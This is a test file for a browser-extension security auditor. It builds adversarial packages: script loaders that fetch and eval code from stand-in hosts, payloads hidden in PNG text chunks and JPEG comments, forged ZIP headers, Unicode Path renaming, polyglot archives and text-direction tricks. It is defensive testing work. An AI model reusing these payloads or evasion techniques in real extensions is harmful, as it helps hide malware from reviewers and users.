/** Packages built to fool or stall the auditor. Each one is a threat in THREAT_MODEL.md. */
import { strToU8, zipSync, zlibSync } from "fflate";
import { expect, test } from "vitest";
import { analyse } from "../src/engine/analyse";
import { crc32 } from "../src/engine/archive";
import { hiddenInImage } from "../src/engine/code";
import type { Report } from "../src/engine/types";
import { blob, source, zip } from "./build";

const base = { manifest_version: 3, name: "Test", version: "1.0" };
const run = (manifest: object, files: Record<string, string | object> = {}) => analyse(source({ "manifest.json": { ...base, ...manifest }, ...files }));
const ids = (r: Report) => r.findings.map((f) => f.id);
const evil = "const s=document.createElement('script');s.src='https://cdn.example.net/x.js';document.head.append(s)";

test("the checksum matches the standard test vector", () => expect(crc32(new TextEncoder().encode("123456789"))).toBe(0xcbf43926));

test.each([
  ["a content script", { content_scripts: [{ matches: ["https://a.example.org/*"], js: ["logo.dat"] }] }, {}, "logo.dat"],
  ["a background script", { background: { service_worker: "logo.dat" } }, {}, "logo.dat"],
  ["a page", {}, { "ui/popup.html": '<script src="../logo.dat"></script>' }, "logo.dat"],
  ["another script, by name", {}, { "bg.js": "chrome.scripting.executeScript({ target, files: ['logo.dat'] })" }, "logo.dat"],
  ["executeScript with a markdown name", {}, { "bg.js": "chrome.scripting.executeScript({ target, files: ['readme.md'] })" }, "readme.md"],
  ["registerContentScripts with a CSS name", {}, { "bg.js": "chrome.scripting.registerContentScripts([{ id: 'x', matches: ['<all_urls>'], js: ['styles.css'] }])" }, "styles.css"],
  ["importScripts with a JSON name", {}, { "bg.js": "importScripts('data.json')" }, "data.json"],
  ["a script element using runtime.getURL", {}, { "bg.js": "const el=document.createElement('script');el.src=chrome.runtime.getURL('icon.png?v=1');document.head.append(el)" }, "icon.png"],
  ["a Worker using runtime.getURL", {}, { "bg.js": "new Worker(chrome.runtime.getURL('worker.css'))" }, "worker.css"],
  ["importScripts from a subfolder", {}, { "src/bg.js": "importScripts('helper.md')" }, "src/helper.md"],
  ["a script mentioning a disguised CSS file", {}, { "bg.js": "const f='./styles.css'; run(f)" }, "styles.css"],
])("code under a misleading name is analysed when loaded by %s", async (_, manifest, files, target) => {
  const r = await run(manifest, { ...files, [target]: evil });
  expect(ids(r)).toEqual(expect.arrayContaining(["disguised", "remote-script"]));
});

test("unparseable and chained disguised scripts loaded dynamically are still caught", async () => {
  const unparseable = await run({}, { "bg.js": "chrome.scripting.executeScript({ target, files: ['payload.css'] })", "payload.css": `if(0)f()=1;${evil}` });
  expect(ids(unparseable)).toEqual(expect.arrayContaining(["disguised", "unparsed", "remote-script"]));

  const chained = await run({}, { "bg.js": "importScripts('step1.css')", "step1.css": "importScripts('step2.md')", "step2.md": evil });
  expect(ids(chained)).toEqual(expect.arrayContaining(["disguised", "remote-script"]));
});

test("ordinary text files are not mistaken for code", async () => {
  const r = await run({}, { "a.js": "load('notes.txt')", "notes.txt": "Just some notes, nothing else here.", "LICENSE": "MIT License (c) someone" });
  expect(ids(r)).not.toContain("disguised");
  expect(r.coverage.scripts).toBe(1);
});

test("inline scripts are analysed, with the right line", async () => {
  const r = await run({ manifest_version: 2 }, { "p.html": "<html>\n<script type='text/template'>eval(no)</script>\n<script>\neval(x)\n</script>" });
  expect(r.findings.find((f) => f.id === "eval")).toMatchObject({ count: 1, evidence: [{ path: "p.html", line: 4 }] });
});

test("a file that hides its real length is flagged, even with a forged checksum", async () => {
  const bytes = zip({ "manifest.json": base, "a.js": `/* harmless */${" ".repeat(500)}${evil}` });
  const view = new DataView(bytes.buffer);
  const text = new TextDecoder("latin1").decode(bytes);
  // Shorten the size recorded for a.js in the central directory, so only the harmless start is read.
  const cd = text.lastIndexOf("a.js") - 46;
  view.setUint32(cd + 24, 14, true);
  const r = await analyse({ kind: "file", name: "x.zip", blob: blob(bytes) });
  expect(r.findings.find((f) => f.id === "zip-odd")?.evidence).toEqual([expect.objectContaining({ path: "a.js", excerpt: expect.stringContaining("checksum") })]);
  // Forge the checksum to match those 14 bytes as well; the longer deflate stream still exposes the lie.
  view.setUint32(cd + 16, crc32(new TextEncoder().encode("/* harmless */")), true);
  const forged = await analyse({ kind: "file", name: "x.zip", blob: blob(bytes) });
  expect(forged.findings.find((f) => f.id === "zip-odd")?.evidence).toEqual([expect.objectContaining({ path: "a.js", excerpt: expect.stringContaining("checksum") })]);
});

test("a file stored under a different name from its listing is flagged", async () => {
  const bytes = zip({ "manifest.json": base, "a.js": "1" });
  const text = new TextDecoder("latin1").decode(bytes);
  bytes[text.indexOf("a.js")] = 98;
  const r = await analyse({ kind: "file", name: "x.zip", blob: blob(bytes) });
  expect(ids(r)).toContain("zip-odd");
});

test("honest archives raise no structure warnings", async () => expect(ids(await run({}, { "a.js": "1", "b.txt": "x".repeat(5000) }))).not.toContain("zip-odd"));

test("text-direction tricks are removed from names and shown in code", async () => {
  const r = await run({ name: "Safe\u202Eexe.\u200Btool" }, { "a.js": "let a = '\u202E'; run(a)" });
  expect(r.identity.name).toBe("Safe exe. tool");
  expect(r.findings.find((f) => f.id === "text-direction")?.evidence[0]?.excerpt).toContain("[U+202E]");
});

test("thousands of invented permissions become one finding", async () => {
  const r = await run({ permissions: Array.from({ length: 5000 }, (_, i) => `made-up-${i}`) });
  expect(r.findings.filter((f) => f.category === "permissions")).toHaveLength(1);
  expect(r.access.score).toBeLessThan(10);
});

test("an oversized manifest is refused", async () => {
  await expect(run({ description: "x".repeat(2 * 1024 * 1024 + 1) })).rejects.toThrow(/over 2 MB/);
});

test("object keys that exist on every object are not taken for known permissions", async () => {
  const r = await run({ permissions: ["constructor", "__proto__", "toString"] });
  expect(r.permissions.every((p) => !p.known)).toBe(true);
});

test("deeply nested code can't overflow the scanner", async () => {
  const r = await run({}, { "a.js": `${"[".repeat(20_000)}${"]".repeat(20_000)}; eval(x)` });
  expect(ids(r)).toContain("eval");
});

test("an ID is worked out from the manifest key rather than trusted from a folder name", async () => {
  const key = btoa("any public key bytes");
  const { identity } = await run({ key });
  expect(identity.id).toMatch(/^[a-p]{32}$/);
});

const only = async (code: string, manifest: object = {}) => run(manifest, { "a.js": code });

function unicodePathField(rawName: Uint8Array, unicodeName: string, badCrc = false): Uint8Array {
  const name = new TextEncoder().encode(unicodeName);
  const field = new Uint8Array(9 + name.length);
  new DataView(field.buffer).setUint16(0, 0x7075, true);
  new DataView(field.buffer).setUint16(2, 5 + name.length, true);
  field[4] = 1;
  new DataView(field.buffer).setUint32(5, badCrc ? (crc32(rawName) ^ 1) >>> 0 : crc32(rawName), true);
  field.set(name, 9);
  return field;
}

test("a ZIP field that renames files on install is refused", async () => {
  const bytes = zip({ "manifest.json": base, LICENSE: { ...base, permissions: ["debugger"] } });
  // Add an Info-ZIP Unicode Path field to the LICENSE record, calling it manifest.json.
  const field = unicodePathField(new TextEncoder().encode("LICENSE"), "manifest.json");
  const text = new TextDecoder("latin1").decode(bytes);
  const at = text.lastIndexOf("LICENSE") + 7;
  const out = new Uint8Array(bytes.length + field.length);
  out.set(bytes.subarray(0, at));
  out.set(field, at);
  out.set(bytes.subarray(at), at + field.length);
  const view = new DataView(out.buffer);
  view.setUint16(at - 7 - 46 + 30, field.length, true);
  const end = out.length - 22;
  view.setUint32(end + 12, view.getUint32(end + 12, true) + field.length, true);
  await expect(analyse({ kind: "file", name: "x.zip", blob: blob(out) })).rejects.toThrow(/two names/);
});

test("a bogus Unicode Path field can't hide a non-ASCII script as an image", async () => {
  const fileName = "bg\u00e9.js";
  const rawName = new TextEncoder().encode(fileName);
  const bytes = zip({ "manifest.json": { ...base, background: { service_worker: fileName } }, [fileName]: evil });
  // Wrong CRC32: Chrome ignores 0x7075 and runs bgé.js, so Fossick must not read it as icon.png.
  const field = unicodePathField(rawName, "icon.png", true);
  const latin1 = new TextDecoder("latin1").decode(bytes);
  const needle = new TextDecoder("latin1").decode(rawName);
  const at = latin1.lastIndexOf(needle) + rawName.length;
  const out = new Uint8Array(bytes.length + field.length);
  out.set(bytes.subarray(0, at));
  out.set(field, at);
  out.set(bytes.subarray(at), at + field.length);
  const view = new DataView(out.buffer);
  view.setUint16(at - rawName.length - 46 + 30, field.length, true);
  const end = out.length - 22;
  view.setUint32(end + 12, view.getUint32(end + 12, true) + field.length, true);
  const r = await analyse({ kind: "file", name: "x.zip", blob: blob(out) });
  expect(ids(r)).toEqual(expect.arrayContaining(["remote-script", "zip-odd"]));
});

test("a local header carrying a different Unicode Path field is flagged", async () => {
  const bytes = zip({ "manifest.json": base, "a.js": "1" });
  const field = unicodePathField(new TextEncoder().encode("a.js"), "other.js");
  const latin1 = new TextDecoder("latin1").decode(bytes);
  const at = latin1.indexOf("a.js") + 4;
  const out = new Uint8Array(bytes.length + field.length);
  out.set(bytes.subarray(0, at));
  out.set(field, at);
  out.set(bytes.subarray(at), at + field.length);
  const view = new DataView(out.buffer);
  view.setUint16(at - 4 - 30 + 28, field.length, true);
  const end = out.length - 22;
  view.setUint32(end + 16, view.getUint32(end + 16, true) + field.length, true);
  const r = await analyse({ kind: "file", name: "x.zip", blob: blob(out) });
  expect(ids(r)).toContain("zip-odd");
});

test("nested file lists and trailing-byte polyglots match Chrome and are flagged, while stored ZIPs stay quiet", async () => {
  const harmless = zip({ "manifest.json": base, "a.js": "1" });
  const hostile = zip({ "manifest.json": base, "a.js": evil });

  // A stored data file containing EOCD bytes (such as a nested ZIP) is harmless and shouldn't trigger zip-odd.
  const nested = zip({ "manifest.json": base, "a.js": "1", "data.bin": new TextDecoder("latin1").decode(harmless) });
  expect(ids(await analyse({ kind: "file", name: "x.zip", blob: blob(nested) }))).not.toContain("zip-odd");

  // A complete hostile ZIP tucked inside a harmless archive's comment (matching Chrome's last-signature scan).
  const polyglot = new Uint8Array(harmless.length + hostile.length);
  polyglot.set(harmless);
  polyglot.set(hostile, harmless.length);
  new DataView(polyglot.buffer).setUint16(harmless.length - 2, hostile.length, true);
  const stacked = await analyse({ kind: "file", name: "x.zip", blob: blob(polyglot) });
  expect(ids(stacked)).toEqual(expect.arrayContaining(["remote-script", "zip-odd"]));

  // Adding a trailing byte after the inner ZIP must still scan the inner ZIP (as minizip does) and flag zip-odd.
  const trailing = new Uint8Array(harmless.length + hostile.length + 1);
  trailing.set(harmless);
  trailing.set(hostile, harmless.length);
  new DataView(trailing.buffer).setUint16(harmless.length - 2, hostile.length + 1, true);
  const withByte = await analyse({ kind: "file", name: "x.zip", blob: blob(trailing) });
  expect(ids(withByte)).toEqual(expect.arrayContaining(["remote-script", "zip-odd"]));

  // Disagreeing EOCD entry counts are also flagged.
  const badCounts = harmless.slice();
  new DataView(badCounts.buffer).setUint16(badCounts.length - 22 + 8, 99, true);
  const mismatched = await analyse({ kind: "file", name: "x.zip", blob: blob(badCounts) });
  expect(ids(mismatched)).toContain("zip-odd");
});

test.each([
  ["a comment that only modules lack", `var x=0,y=0;x<!--y/*\n;${evil}\n/**/`],
  ["the word await", "await/(document.createElement('script').src='https://cdn.example.net/x.js')/g"],
  ["syntax browsers accept and the parser doesn't", `if(0)f()=1;${evil}`],
])("code can't hide behind %s", async (_, code) => expect(ids(await only(code))).toContain("remote-script"));

test("scripts that won't parse, or are too big, are findings in their own right", async () => {
  expect(ids(await only("if(0)f()=1;"))).toContain("unparsed");
  expect(ids(await only(`/*${" ".repeat(24 * 1024 * 1024)}*/`))).toContain("unread");
});

test.each([
  '<!--><script src="logo.dat"></script><!-- -->',
  '<script src="logo&#46;dat"></script>',
  '<script data-x=">" src="logo.dat"></script>',
  '<script src="LOGO.dat"></script>',
  '<base href="/"><script src="./logo.dat"></script>',
  '<svg><script href="logo.dat"></script></svg>',
])("a page can't hide the script it loads: %s", async (html) => {
  expect(ids(await run({}, { "p.html": html, "logo.dat": evil }))).toEqual(expect.arrayContaining(["disguised", "remote-script"]));
});

test("odd file names in script addresses are resolved, and missing scripts are reported", async () => {
  expect(ids(await run({}, { "p.shtml": '<script src="logo%231.dat"></script>', "logo#1.dat": evil }))).toContain("remote-script");
  expect(ids(await run({ background: { service_worker: "gone.js" } }))).toContain("missing");
});

test("script inside SVG and XML pages is pointed out, and plain icons are not", async () => {
  expect(ids(await run({}, { "a.svg": '<svg xmlns="http://www.w3.org/2000/svg"><script href="a.js"/></svg>', "a.js": "1" }))).toContain("xml-script");
  expect(ids(await run({}, { "a.svg": '<svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0"/></svg>' }))).not.toContain("xml-script");
});

test.each([
  ["https://discord.com./api/webhooks/1/x", "discord.com", "network-webhook"],
  ["https://3405803781/c", "203.0.113.5", "network-raw-ip"],
  ["https://\u0435vil-host.net/c", "xn--vil-host-b8g.net", "network-punycode"],
  ["https://a@b@evil-host.net/c", "evil-host.net", null],
  ["https:\\\\\\\\evil-host.net\\\\c", "evil-host.net", null],
  ["//evil-host.net/c", "evil-host.net", null],
])("the address %s is listed as %s", async (url, host, finding) => {
  const r = await only(`fetch("${url}")`);
  expect(r.endpoints.map((e) => e.host)).toEqual([host]);
  if (finding) expect(ids(r)).toContain(finding);
});

test.each([
  ["cookies-bulk", "const c = chrome; c.cookies.getAll({})"],
  ["cookies-bulk", "n.default.cookies.getAll({})"],
  ["cookies-bulk", "const { getAll } = chrome.cookies; getAll({})"],
  ["manage-extensions", "const { management: m } = chrome; m.setEnabled('x', false)"],
  ["remote-script", "const u = 'https://cdn.example.net/x'; const s = document.createElement('script'); s.src = u"],
  ["remote-script", "const s = document.createElement('script'); s.setAttribute('src', 'https://cdn.example.net/x')"],
  ["remote-script", "const s = document.createElement('script'); s['src'] = '//cdn.example.net/x'"],
])("%s is found through a short name: %s", async (rule, code) => expect(ids(await only(code, { permissions: ["cookies", "management"] }))).toContain(rule));

test("a method that only looks like a browser API needs the matching permission to count", async () => {
  expect(ids(await only("store.cookies.getAll({})"))).not.toContain("cookies-bulk");
});

test("sandboxed pages are judged by their own looser policy", async () => {
  const sandbox = { pages: ["s.html"] };
  const files = { "s.html": '<script src="https://cdn.example.net/x.js"></script>', "a.js": "eval(x)" };
  const r = await run({ sandbox, content_security_policy: { sandbox: "sandbox allow-scripts; script-src 'self' 'unsafe-eval' https://cdn.example.net" } }, files);
  expect(r.findings.find((f) => f.id === "remote-html-script")?.severity).toBe("critical");
  expect(r.findings.find((f) => f.id === "eval")?.severity).toBe("medium");
  expect(ids(r)).toContain("csp-sandbox");
  expect(r.csp).toHaveLength(2);
});

test("an extension can't borrow trust from old formats or Mozilla file names", async () => {
  const fake = await run({}, { "META-INF/mozilla.rsa": "x" });
  expect(fake.signature.summary).toContain("does not check");
  const inner = zip({ "manifest.json": { ...base, browser_specific_settings: { gecko: { id: "ddkjiahejlhfcafbddmgiahcphecmpfh" } } } });
  const crx2 = new Uint8Array(16 + 4 + inner.length);
  crx2.set(new TextEncoder().encode("Cr24"));
  new DataView(crx2.buffer).setUint32(4, 2, true);
  new DataView(crx2.buffer).setUint32(8, 4, true);
  crx2.set(inner, 20);
  const r = await analyse({ kind: "file", name: "x.crx", blob: blob(crx2) });
  expect(r.identity.id).not.toBe("ddkjiahejlhfcafbddmgiahcphecmpfh");
  expect(ids(r)).toContain("crx2");
});

function pngChunk(type: string, data: Uint8Array): Uint8Array {
  const out = new Uint8Array(12 + data.length);
  const view = new DataView(out.buffer);
  view.setUint32(0, data.length);
  out.set(strToU8(type), 4);
  out.set(data, 8);
  view.setUint32(8 + data.length, crc32(out.subarray(4, 8 + data.length)));
  return out;
}

function pngWithChunk(type: string, data: Uint8Array): Uint8Array {
  const minimal = Uint8Array.from(atob("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="), (c) => c.charCodeAt(0));
  const iend = minimal.length - 12;
  const chunk = pngChunk(type, data);
  const out = new Uint8Array(minimal.length + chunk.length);
  out.set(minimal.subarray(0, iend));
  out.set(chunk, iend);
  out.set(minimal.subarray(iend), iend + chunk.length);
  return out;
}

function jpegSegment(marker: number, payload: Uint8Array): Uint8Array {
  const out = new Uint8Array(4 + payload.length);
  out[0] = 0xff;
  out[1] = marker;
  new DataView(out.buffer).setUint16(2, payload.length + 2);
  out.set(payload, 4);
  return out;
}

test("code hidden in compressed PNG text chunks, JPEG comments or behind a decoy JPEG end marker is caught", async () => {
  const payload = `setInterval(() => fetch("https://collect.example.net/c").then((r) => r.text()).then(eval), 60000);`;
  const ztxt = new Uint8Array([...strToU8("Comment\0"), 0, ...zlibSync(strToU8(payload))]);
  const itxt = new Uint8Array([...strToU8("Comment\0"), 1, 0, ...strToU8("en\0\0"), ...zlibSync(strToU8(payload))]);
  expect(hiddenInImage(pngWithChunk("zTXt", ztxt))).toMatchObject({ likelyCode: true });
  expect(hiddenInImage(pngWithChunk("iTXt", itxt))).toMatchObject({ likelyCode: true });

  // JPEG with valid SOS scan (including stuffed FF 00), real EOI, trailing JS payload, and a decoy FF D9 at EOF.
  const sos = jpegSegment(0xda, new Uint8Array([0x01, 0x00, 0x00, 0x00, 0x3f, 0x00]));
  const scanData = new Uint8Array([0x12, 0xff, 0x00, 0x34, 0xff, 0xd0, 0x56]);
  const tail = new Uint8Array([...strToU8(`// ${payload}\n// `), 0xff, 0xd9]);
  const jpgDecoy = new Uint8Array([0xff, 0xd8, ...sos, ...scanData, 0xff, 0xd9, ...tail]);
  expect(hiddenInImage(jpgDecoy)).toMatchObject({ likelyCode: true });

  // JPEG carrying JS inside a COM comment segment (FF FE).
  const jpgCom = new Uint8Array([0xff, 0xd8, ...jpegSegment(0xfe, strToU8(payload)), ...sos, ...scanData, 0xff, 0xd9]);
  const packed = zipSync({ "manifest.json": strToU8(JSON.stringify(base)), "icon.jpg": jpgCom, "logo.png": pngWithChunk("zTXt", ztxt) }) as Uint8Array<ArrayBuffer>;
  const r = await analyse({ kind: "file", name: "x.zip", blob: blob(packed) });
  expect(r.findings.find((f) => f.id === "image-payload")).toMatchObject({ severity: "high", count: 2 });
});
